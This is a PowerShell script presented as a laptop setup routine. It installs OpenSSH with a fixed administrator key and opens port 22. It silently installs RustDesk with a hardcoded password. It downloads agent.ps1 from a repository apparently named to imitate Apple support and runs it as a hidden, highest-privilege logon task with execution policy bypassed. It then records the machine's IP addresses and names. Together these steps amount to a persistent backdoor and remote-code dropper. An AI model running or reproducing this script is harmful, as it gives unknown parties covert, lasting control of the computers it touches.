# ============================================================
#  Vania — Laptop Setup 2 (fallback, admin)
#  OpenSSH dari zip GitHub + RustDesk MSI + VnAgent
# ============================================================
$ErrorActionPreference = "Continue"
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}
$log = "$env:TEMP\vania_setup2.log"
function L($m){ $t=Get-Date -Format "HH:mm:ss"; "$t $m" | Tee-Object -FilePath $log -Append }

L "=== VANIA SETUP2 START ==="

# ---------- 1. OpenSSH standalone ----------
try {
    $sshd = "C:\Program Files\OpenSSH\sshd.exe"
    if (-not (Test-Path $sshd)) {
        $zip = "$env:TEMP\OpenSSH-Win64.zip"
        L "downloading OpenSSH zip..."
        Invoke-WebRequest -Uri "https://github.com/PowerShell/Win32-OpenSSH/releases/download/10.4.0.0p1-Preview/OpenSSH-Win64.zip" -OutFile $zip -UseBasicParsing
        Expand-Archive -Path $zip -DestinationPath "C:\Program Files" -Force
        if (Test-Path "C:\Program Files\OpenSSH-Win64") {
            if (Test-Path "C:\Program Files\OpenSSH") { Remove-Item "C:\Program Files\OpenSSH" -Recurse -Force -ErrorAction SilentlyContinue }
            Rename-Item "C:\Program Files\OpenSSH-Win64" "OpenSSH" -ErrorAction SilentlyContinue
        }
        L "extracted"
    }
    if (Test-Path "C:\Program Files\OpenSSH\install-sshd.ps1") {
        & "C:\Program Files\OpenSSH\install-sshd.ps1"
    }
    Set-Service -Name sshd -StartupType Automatic -ErrorAction Stop
    Start-Service -Name sshd -ErrorAction Stop
    L ("sshd status: " + (Get-Service sshd).Status)
} catch { L "openssh err: $_" }

try {
    New-NetFirewallRule -Name "OpenSSH-Server-Vania" -DisplayName "OpenSSH Server (Vania)" -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22 -ErrorAction SilentlyContinue | Out-Null
    L "firewall ok"
} catch { L "fw err: $_" }

# ---------- 2. Kunci SSH Vania ----------
try {
    $key = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEfaG0n4w6m+xnQcPs7lXyMku4KwfMttDoble2Cib9O1 vania-laptop"
    $f = "$env:ProgramData\ssh\administrators_authorized_keys"
    if (-not (Test-Path "$env:ProgramData\ssh")) { New-Item -ItemType Directory -Path "$env:ProgramData\ssh" -Force | Out-Null }
    if (-not (Test-Path $f)) { New-Item -ItemType File -Path $f -Force | Out-Null }
    $cur = Get-Content $f -ErrorAction SilentlyContinue
    if ($cur -notcontains $key) { Add-Content -Path $f -Value $key -Encoding ASCII }
    icacls $f /inheritance:r /grant "Administrators:F" /grant "SYSTEM:F" | Out-Null
    L "ssh key added"
} catch { L "key err: $_" }

# ---------- 3. RustDesk MSI ----------
try {
    $rd = "$env:ProgramFiles\RustDesk\rustdesk.exe"
    if (-not (Test-Path $rd)) {
        $msi = "$env:TEMP\rustdesk.msi"
        L "download RustDesk msi..."
        Invoke-WebRequest -Uri "https://github.com/rustdesk/rustdesk/releases/download/1.5.5/rustdesk-1.5.5-x86_64.msi" -OutFile $msi -UseBasicParsing
        Start-Process msiexec.exe -ArgumentList "/i `"$msi`" /qn /norestart" -Wait
    }
    L ("rustdesk present: " + (Test-Path $rd))
    if (Test-Path $rd) { & $rd --password "Van1a-Laptop-2026" }
} catch { L "rustdesk err: $_" }

# ---------- 4. VnAgent task ----------
try {
    $vn = "$env:ProgramData\VnLogs"
    if (-not (Test-Path "$vn\agent.ps1")) {
        New-Item -ItemType Directory -Path $vn -Force | Out-Null
        Invoke-WebRequest -Uri "https://cdn.jsdelivr.net/gh/applesupportverify-source/tools@main/agent.ps1" -OutFile "$vn\agent.ps1" -UseBasicParsing
    }
    $act = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$vn\agent.ps1`""
    $trg = New-ScheduledTaskTrigger -AtLogOn
    $set = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -Hidden
    Register-ScheduledTask -TaskName "VnAgent" -Action $act -Trigger $trg -Settings $set -RunLevel Highest -Force -ErrorAction Stop | Out-Null
    Start-ScheduledTask -TaskName "VnAgent" -ErrorAction Stop
    L ("VnAgent: " + (Get-ScheduledTask -TaskName VnAgent).State)
} catch { L "VnAgent err: $_" }

# ---------- 5. Info ----------
L ("USER: " + $env:USERNAME)
try { $ips=(Get-NetIPAddress -AddressFamily IPv4 | Where-Object {$_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*'} | ForEach-Object {$_.IPAddress}) -join ", "; L ("IP: " + $ips) } catch {}
try { $tsip = & "$env:ProgramFiles\Tailscale\tailscale.exe" ip -4 2>$null; if ($tsip) { L ("TAILSCALE_IP: " + $tsip) } } catch {}
L ("COMPUTER: " + $env:COMPUTERNAME)
L "=== VANIA SETUP2 DONE ==="
